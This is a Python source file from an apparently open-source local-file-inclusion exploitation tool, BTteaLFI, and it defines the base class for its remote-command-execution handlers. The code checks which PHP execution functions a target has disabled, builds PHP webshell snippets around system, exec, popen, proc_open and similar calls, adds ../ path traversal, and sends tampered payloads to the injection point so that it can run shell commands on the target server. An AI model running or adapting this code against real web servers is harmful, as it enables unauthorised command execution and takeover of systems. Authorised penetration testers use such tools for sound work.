# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
from lib.techniques.base import combine_injection
from lib.tamper import apply_tampers
from lib.logger import random_string


class BaseRceHandler:
    """Base class for os-shell RCE handlers."""

    EXEC_FUNCS = [
        'passthru', 'system', 'shell_exec',
        'exec', 'popen', 'proc_open',
    ]

    def __init__(self, config, http_client, finding, parts, inject_idx):
        self.config = config
        self.client = http_client
        self.finding = finding
        self.parts = parts
        self.inject_idx = inject_idx
        self.logger = config.logger
        self.prefix_marker = random_string()
        self.suffix_marker = random_string()
        self._disabled_funcs = None
        self._exec_func = None

    def _detect_disabled_functions(self):
        """Return cached set of disabled function names."""
        if self._disabled_funcs is not None:
            return self._disabled_funcs
        self._disabled_funcs = set()
        return self._disabled_funcs

    def _probe_disable_functions(self, php_exec_fn):
        """Probe disable_functions via ini_get.

        *php_exec_fn* is a callable(php_code) -> response_body_str
        that evaluates arbitrary PHP and returns the output text.
        Returns a set of lowercase disabled function names.
        """
        if self._disabled_funcs is not None:
            return self._disabled_funcs

        marker = random_string()
        php = (f'echo "{marker}";'
               f'echo ini_get("disable_functions");'
               f'echo "{marker}";')
        body = php_exec_fn(php)
        if body and marker in body:
            m = re.search(
                re.escape(marker) + r'(.*?)' + re.escape(marker),
                body, re.DOTALL)
            if m:
                raw = m.group(1).strip()
                if raw:
                    funcs = {f.strip().lower()
                             for f in raw.split(',')}
                    self._disabled_funcs = funcs
                    disabled_exec = [
                        f for f in self.EXEC_FUNCS
                        if f in funcs]
                    if disabled_exec:
                        self.logger.info(
                            f"disable_functions detected: "
                            f"{', '.join(disabled_exec)}")
                    return self._disabled_funcs
        self._disabled_funcs = set()
        return self._disabled_funcs

    def _get_available_exec_funcs(self):
        """Return ordered list of exec functions not in disable_functions."""
        disabled = self._detect_disabled_functions()
        if not disabled:
            return list(self.EXEC_FUNCS)
        available = [f for f in self.EXEC_FUNCS
                     if f not in disabled]
        if not available:
            self.logger.warning(
                "all exec functions appear disabled")
        return available

    @staticmethod
    def _php_exec_code(func_name, cmd_expr):
        """Generate PHP code to execute a command with the given function.

        *cmd_expr* is a PHP expression that evaluates to the command
        string (e.g. ``hex2bin("...")``, ``$_SERVER['HTTP_X_C']``).
        Returns a PHP statement string (no trailing semicolon).
        """
        if func_name in ('passthru', 'system'):
            return f'{func_name}({cmd_expr})'
        if func_name == 'shell_exec':
            return f'echo shell_exec({cmd_expr})'
        if func_name == 'exec':
            return (f'exec({cmd_expr},$o);'
                    f'echo implode(chr(10),$o)')
        if func_name == 'popen':
            return (f'echo stream_get_contents('
                    f'popen({cmd_expr},"r"))')
        if func_name == 'proc_open':
            return (
                f'$p=proc_open({cmd_expr},'
                f'array(1=>array("pipe","w"),'
                f'2=>array("pipe","w")),$ps);'
                f'echo stream_get_contents($ps[1]);'
                f'proc_close($p)')
        return f'{func_name}({cmd_expr})'

    @staticmethod
    def _php_webshell(prefix_marker, suffix_marker, func_name,
                      cmd_expr):
        """Build a full webshell PHP snippet."""
        exec_code = BaseRceHandler._php_exec_code(
            func_name, cmd_expr)
        return (f'<?php echo"{prefix_marker}";'
                f'{exec_code};'
                f'echo"{suffix_marker}";die;?>')

    def _lfi_path(self, abs_path):
        """Prepend ``../`` traversal to an absolute path if needed.

        Skips traversal for Windows drive-letter paths (e.g. ``C:/...``).
        When ``suffix_ext`` is set, strip that extension from the path
        so that include() re-appends it correctly.
        """
        depth = self.config.found_move
        ext = self.config.suffix_ext
        if self.config.found_absolute or not depth:
            path = abs_path
        else:
            import re as _re
            rel = _re.sub(r'^[A-Za-z]:[\\/]', '', abs_path).lstrip('/')
            path = '../' * depth + rel
        if ext and path.endswith(ext):
            path = path[:-len(ext)]
        return path

    def setup(self):
        """Test if this RCE method works. Returns True on success."""
        test_marker = random_string()
        output = self.execute(f'echo {test_marker}')
        if output is None:
            return False
        return test_marker in output

    def execute(self, cmd):
        """Execute command and return output string, or None on failure."""
        raise NotImplementedError

    def cleanup(self):
        """Optional cleanup when shell exits."""
        pass

    def _extract_output(self, body):
        """Extract command output between prefix and suffix markers."""
        if not body:
            return None
        pattern = (re.escape(self.prefix_marker)
                   + r'(.*?)'
                   + re.escape(self.suffix_marker))
        m = re.search(pattern, body, re.DOTALL)
        if m:
            return m.group(1).strip()
        return None

    def _send_lfi(self, payload_str, extra_headers=None,
                  method_override=None, post_body=None,
                  silent=False):
        """Send a request with the given payload injected at the
        LFI injection point.  Returns HTTPResponse, 'Q', or None."""
        full_payload = (self.config.prefix + payload_str
                        + self.config.suffix)
        full_payload = apply_tampers(
            self.config.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        self.logger.payload(test_case)

        if self.finding.http_method == 'GET':
            resp = self.client.send_request(
                url_override=test_case,
                extra_headers=extra_headers,
                method_override=method_override,
                post_override=post_body,
                silent=silent)
        else:
            resp = self.client.send_request(
                post_override=post_body or test_case,
                extra_headers=extra_headers,
                method_override=method_override,
                silent=silent)

        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return resp
